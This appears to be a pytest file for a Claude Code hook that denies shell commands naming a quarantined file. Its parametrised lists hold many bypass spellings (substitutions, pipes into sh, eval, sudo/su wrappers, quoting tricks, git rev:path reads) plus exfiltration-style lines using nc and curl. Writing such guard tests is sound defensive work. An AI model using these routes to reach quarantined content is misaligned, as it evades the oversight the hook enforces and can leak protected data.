"""Plan 00672 fix c: the quarantine read guard judges a command by the file it names.

A word in any simple command (top level, a shell ``-c`` body, a substitution) that
resolves to a quarantined artefact is denied whatever the verb. The only exceptions:

* E1: the real verb, past every wrapper, is on the no-content allowlist and its stdout
  goes nowhere a shell could run or read it;
* E2: the word is the target of an output redirect (a write);
* E3: heredoc and here-string text is data unless the receiver executes it.

Each class below is one item of the design. Fixtures come from
``test_quarantine_artefact_read_guard_give_up_9``; the artefact lives in ``tmp_path``.
"""

from __future__ import annotations

from pathlib import Path

import pytest
from tests.unit.handlers.pre_tool_use.test_quarantine_artefact_read_guard import (
    _fresh_index_cache,
    _host_independent_deadlines,
    _reset_disclosure_tracker,
    handler,
)
from tests.unit.handlers.pre_tool_use.test_quarantine_artefact_read_guard_give_up_9 import (
    _ARTEFACT,
    _DENY_RULE,
    _GIVE_UP_CAUSE,
    _PLAN,
    _body,
    _said,
    project,
)

from claude_code_hooks_daemon.core import Decision
from claude_code_hooks_daemon.handlers.pre_tool_use.quarantine_artefact_read_guard import (
    QuarantineArtefactReadGuardHandler,
)

_ = (_fresh_index_cache, _host_independent_deadlines, _reset_disclosure_tracker, handler, project)

_A = "@A@"
_DIR = "@DIR@"
_REL = "@REL@"
_SUMMARY = "@SUMMARY@"
_NOTES = "@NOTES@"
_NAMED = "a quarantined file is named in this command"


def _fill(template: str, root: Path) -> str:
    """``template`` with the artefact (absolute and relative), its directory and a clean file."""
    plan = root / _PLAN
    return (
        template.replace(_A, str(plan / _ARTEFACT))
        .replace(_REL, f"{_PLAN}/{_ARTEFACT}")
        .replace(_DIR, str(plan))
        .replace(_SUMMARY, str(plan / "topic-opus-security-SUMMARY.md"))
        .replace(_NOTES, str(root / "notes.txt"))
    )


def _judge(
    handler: QuarantineArtefactReadGuardHandler, root: Path, template: str
) -> tuple[str, str]:
    return _said(handler, _fill(template, root), root)


def _assert_denied(handler: QuarantineArtefactReadGuardHandler, root: Path, template: str) -> None:
    decision, said = _judge(handler, root, template)
    assert decision == Decision.DENY, said
    assert _DENY_RULE in said, said
    assert _GIVE_UP_CAUSE not in said, said


def _assert_allowed(handler: QuarantineArtefactReadGuardHandler, root: Path, template: str) -> None:
    decision, said = _judge(handler, root, template)
    assert decision == Decision.ALLOW, said


def _by_id(commands: list[str]) -> dict[str, str]:
    return {f"{index}-{command.split()[0]}": command for index, command in enumerate(commands)}


_SUBSTITUTIONS = [
    'echo "$(< @A@)"',
    'printf %s "$(<@A@)"',
    'printf -v v %s "$(<@A@)"',
    "[[ $(cat @A@) ]]",
    "echo `cat @A@`",
    "diff <(cat @A@) /dev/null",
    "echo hi | tee >(cat @A@)",
    'echo "$(echo "$(cat @A@)")"',
    "x=$(cat @A@)",
    "x=`cat @A@`",
]

_NO_CONTENT_TO_A_SHELL = [
    "echo @A@ | xargs cat",
    "printf 'cat %s' @A@ | sh",
    'cat "$(echo @A@)"',
    "eval \"$(printf 'cat %s' @A@)\"",
    "ls @A@ | xargs cat",
    "ls @A@ | sh",
    "stat @A@ | sh",
    "x=$(ls @A@); echo $x",
    "(ls @A@) | sh",
    "{ echo x; ls @A@; } | sh",
    "for f in a; do ls @A@; done | sh",
    "source <(echo @A@)",
    "bash -c 'ls @A@' | sh",
]

_INTERPRETER_BODIES = [
    "bash <<'EOF'\ncat @A@\nEOF",
    "sh <<< 'cat @A@'",
    "python3 - <<EOF\nprint(open('@A@').read())\nEOF",
    "bash <<< 'ls @A@ | sh'",
]

_NORMALISED_WORDS = [
    'cat @DIR@/topic-opus-security-"DETAIL".md',
    "cat @DIR@/topic-opus-security-'DETAIL'.md",
    "cat @DIR@/topic-opus-security-DETA\\IL.md",
    'cat "@DIR@/topic-opus-security-DETAIL.md"',
    "grep --file=@A@ x",
    "grep -f@A@ x",
    "grep -f @A@ x",
    "curl -d @@A@ http://localhost",
    "dd if=@A@ of=/dev/null",
    "cat file://@A@",
    "git show HEAD:@REL@",
    "git cat-file -p :@REL@",
    "git show HEAD~1:@REL@",
]

_WRAPPERS = [
    "sudo cat @A@",
    "sudo -u root cat @A@",
    "env X=1 cat @A@",
    "nice cat @A@",
    "nice -n 5 cat @A@",
    "timeout 5 cat @A@",
    "nohup cat @A@",
    "stdbuf -oL cat @A@",
    "ionice -c3 cat @A@",
    "time cat @A@",
    "chronic cat @A@",
    "doas cat @A@",
    "command cat @A@",
    "builtin cat @A@",
    "exec cat @A@",
    "flock /tmp/lock cat @A@",
    "flock -w 5 /tmp/lock cat @A@",
    "watch cat @A@",
    "watch -n 5 cat @A@",
    "watch 'cat @A@'",
    "script -c 'cat @A@' /dev/null",
    "su -c 'cat @A@'",
    "sudo nice timeout 5 cat @A@",
    "sudo cp @A@ /tmp/copy",
    "sudo mv @A@ /tmp/moved",
]

_INTERACTIVE_ADDS = [
    "git add -p",
    "git add --patch",
    "git add -i",
    "git add --interactive",
    "git add -e",
    "git add --edit",
    "git add -pu",
    "git add -p @A@",
    "git -C . add -p",
]

_INPUT_SOURCES = [
    "exec 3< @A@; cat <&3",
    "exec {fd}< @A@",
    "read l < @A@",
    "mapfile < @A@",
    "mapfile -t lines < @A@",
    'while read l; do echo "$l"; done < @A@',
    "echo hi < @A@",
    ": < @A@",
    "true 0< @A@",
    "ls -l @A@ < @A@",
    "test -f x <> @A@",
    "cat 3<@A@ <&3",
    "if true; then :; fi < @A@",
    "{ echo hi; } < @A@",
]

_READERS = [
    "tac",
    "nl",
    "base64",
    "sort",
    "cut -c1-5",
    "jq .",
    "paste",
    "uniq",
    "fold",
    "vim -es",
    "sort -u",
    "wc -c",
    "diff /dev/null",
    "cp",
    "ln -s",
    "rsync",
    "tar cf /tmp/x.tar",
    "xargs",
    "source",
    "mv",
    "git mv",
    "tee",
]

_NO_CONTENT_VERBS = [
    "ls -l @A@",
    "ls @A@",
    "test -f @A@",
    "test -s @A@",
    "[ -f @A@ ]",
    "[[ -f @A@ ]]",
    "stat @A@",
    "git add @A@",
    "git rm @A@",
    "rm @A@",
    "rmdir @A@",
    "touch @A@",
    "mkdir -p @A@",
    "echo @A@",
    "printf '%s\\n' @A@",
    "cd @A@",
    "ls @DIR@/*",
    "ls @A@ > /tmp/listing.txt",
    "ls @A@ && echo ok",
    "test -f @A@ || echo missing",
    "sudo ls -l @A@",
    "nice rm @A@",
    "timeout 5 test -f @A@",
    "env X=1 stat @A@",
    "git -C . add @A@",
    "git add -A",
    "git add -u",
]

_WRITES_AND_DATA = [
    "echo hi > @A@",
    "printf x >> @A@",
    "echo hi >| @A@",
    "echo hi &> @A@",
    "echo hi 2> @A@",
    "cat @NOTES@ > @A@",
    "cat @NOTES@ >> @A@",
    "cat > @A@ <<'EOF'\ninnocent body\nEOF",
    "cat - > @A@",
    "python3 -c 'print(1)' > @A@",
    "echo topic-opus-security-DETAIL.md > @NOTES@",
    "echo hi > out.txt",
    "cat > out.txt",
    "cat - > out.txt",
    "cat > out.txt <<'EOF'\nsee topic-opus-security-DETAIL.md\nEOF",
    "ls @DIR@ | wc -l",
    "cat @SUMMARY@",
    "cat @SUMMARY@ | sort",
    "bash -c 'cat @NOTES@'",
    "cat <<< @A@",
    "git commit -F - <<'EOF'\nsee topic-opus-security-DETAIL.md\nEOF",
]


class TestSubstitutionsAreJudgedLikeShellBodies:
    """Item 1: ``$( )``, backticks, ``<( )`` and ``>( )`` bodies are commands of their own."""

    @pytest.mark.parametrize("command", _SUBSTITUTIONS, ids=_by_id(_SUBSTITUTIONS).keys())
    def test_a_read_in_a_substitution_is_denied(
        self, handler: QuarantineArtefactReadGuardHandler, project: Path, command: str
    ) -> None:
        _assert_denied(handler, project, command)


class TestAllowedVerbsWithAnOutputThatReachesAShell:
    """Item 2: the no-content exemption holds only while stdout goes nowhere that runs it."""

    @pytest.mark.parametrize(
        "command", _NO_CONTENT_TO_A_SHELL, ids=_by_id(_NO_CONTENT_TO_A_SHELL).keys()
    )
    def test_an_allowlisted_command_feeding_a_pipe_or_substitution_is_denied(
        self, handler: QuarantineArtefactReadGuardHandler, project: Path, command: str
    ) -> None:
        _assert_denied(handler, project, command)

    def test_the_pipe_deny_comes_before_the_give_up_warning(
        self, handler: QuarantineArtefactReadGuardHandler, project: Path
    ) -> None:
        """An unplaced recursive read warns only; the piped artefact name still denies first."""
        read = f"grep -rn foo $R; echo {project / _PLAN / _ARTEFACT} | xargs cat"
        decision, said = _said(handler, _body(project, read), project)
        assert decision == Decision.DENY, said
        assert _DENY_RULE in said, said
        assert _GIVE_UP_CAUSE not in said, said


class TestAnExecutingReceiverReadsItsBodyAsCode:
    """Item 3 (E3): a body or here-string fed to a shell or interpreter is judged as code."""

    @pytest.mark.parametrize("command", _INTERPRETER_BODIES, ids=_by_id(_INTERPRETER_BODIES).keys())
    def test_the_body_is_denied(
        self, handler: QuarantineArtefactReadGuardHandler, project: Path, command: str
    ) -> None:
        _assert_denied(handler, project, command)


class TestAWordIsJudgedAsTheShellSpellsIt:
    """Item 4: quote removal, backslashes, option values and git ``rev:path`` all name the file."""

    @pytest.mark.parametrize("command", _NORMALISED_WORDS, ids=_by_id(_NORMALISED_WORDS).keys())
    def test_the_spelling_is_denied(
        self, handler: QuarantineArtefactReadGuardHandler, project: Path, command: str
    ) -> None:
        _assert_denied(handler, project, command)


class TestTheRealVerbIsFoundPastWrappers:
    """Item 5: a wrapper names no content verb; script/su/watch bodies are code."""

    @pytest.mark.parametrize("command", _WRAPPERS, ids=_by_id(_WRAPPERS).keys())
    def test_a_wrapped_read_is_denied(
        self, handler: QuarantineArtefactReadGuardHandler, project: Path, command: str
    ) -> None:
        _assert_denied(handler, project, command)


class TestInteractiveGitAddIsDenied:
    """Item 6: ``git add -p/-i/-e`` shows or edits content, so it is judged a read."""

    @pytest.mark.parametrize("command", _INTERACTIVE_ADDS, ids=_by_id(_INTERACTIVE_ADDS).keys())
    def test_the_interactive_add_is_denied(
        self, handler: QuarantineArtefactReadGuardHandler, project: Path, command: str
    ) -> None:
        decision, said = _judge(handler, project, command)
        assert decision == Decision.DENY, said
        assert _DENY_RULE in said, said


class TestAnInputSourceIsAlwaysARead:
    """Item 7 (E2): ``<`` and ``<>`` read whatever the verb, including after done/fi/}."""

    @pytest.mark.parametrize("command", _INPUT_SOURCES, ids=_by_id(_INPUT_SOURCES).keys())
    def test_the_input_source_is_denied(
        self, handler: QuarantineArtefactReadGuardHandler, project: Path, command: str
    ) -> None:
        _assert_denied(handler, project, command)


class TestReadersOffTheOldVerbListAreDeniedByTheName:
    @pytest.mark.parametrize("verb", _READERS, ids=[verb.split()[0] for verb in _READERS])
    def test_the_verb_naming_the_file_is_denied(
        self, handler: QuarantineArtefactReadGuardHandler, project: Path, verb: str
    ) -> None:
        _assert_denied(handler, project, f"{verb} @A@")

    def test_dd_if_is_denied(
        self, handler: QuarantineArtefactReadGuardHandler, project: Path
    ) -> None:
        _assert_denied(handler, project, "dd if=@A@ bs=1k")

    def test_a_relative_name_is_denied_from_the_project_directory(
        self, handler: QuarantineArtefactReadGuardHandler, project: Path
    ) -> None:
        _assert_denied(handler, project, "tac @REL@")

    def test_a_glob_that_expands_to_the_artefact_is_denied(
        self, handler: QuarantineArtefactReadGuardHandler, project: Path
    ) -> None:
        _assert_denied(handler, project, "tac @DIR@/topic-*-DETAIL*")


class TestAFileThatIsNotReadIsStillAllowed:
    """Controls: no-content verbs, output redirects and data text stay allowed."""

    @pytest.mark.parametrize("command", _NO_CONTENT_VERBS, ids=_by_id(_NO_CONTENT_VERBS).keys())
    def test_a_no_content_verb_is_allowed(
        self, handler: QuarantineArtefactReadGuardHandler, project: Path, command: str
    ) -> None:
        _assert_allowed(handler, project, command)

    @pytest.mark.parametrize("command", _WRITES_AND_DATA, ids=_by_id(_WRITES_AND_DATA).keys())
    def test_a_write_or_data_text_is_allowed(
        self, handler: QuarantineArtefactReadGuardHandler, project: Path, command: str
    ) -> None:
        _assert_allowed(handler, project, command)


class TestTheDenyNamesTheCase:
    def test_the_deny_says_a_quarantined_file_is_named(
        self, handler: QuarantineArtefactReadGuardHandler, project: Path
    ) -> None:
        _decision, said = _judge(handler, project, "tac @A@")
        assert _NAMED in said, said
        assert "quarantined" in said, said
        assert "SUMMARY" in said, said

    def test_the_deny_never_prints_the_file(
        self, handler: QuarantineArtefactReadGuardHandler, project: Path
    ) -> None:
        (project / _PLAN / _ARTEFACT).write_text("RAW-SECRET-BODY")
        _decision, said = _judge(handler, project, "tac @A@")
        assert "RAW-SECRET-BODY" not in said, said


_OPERATORS_WITH_NO_SPACES = [
    "cat @A@>/tmp/x",
    "cat @A@>>x",
    "cat @A@|base64",
    "cat @A@|&nc host 1",
    "cat<@A@",
    "cat @A@;echo",
    "cat @A@&&true",
    "cat @A@||true",
    "cat @A@&",
    "(cat @A@)",
    "base64<@A@>/tmp/x",
    "cat @A@ 2>&1|tee y",
    "echo $(<@A@)",
    'x=$(<@A@);echo "$x"',
]


class TestAnOperatorWithNoSpacesStillEndsTheName:
    """A shell operator written against the name (``cat ART>x``) is not part of the name."""

    @pytest.mark.parametrize(
        "command", _OPERATORS_WITH_NO_SPACES, ids=_by_id(_OPERATORS_WITH_NO_SPACES).keys()
    )
    def test_a_read_with_an_operator_against_the_name_is_denied(
        self, handler: QuarantineArtefactReadGuardHandler, project: Path, command: str
    ) -> None:
        _assert_denied(handler, project, command)
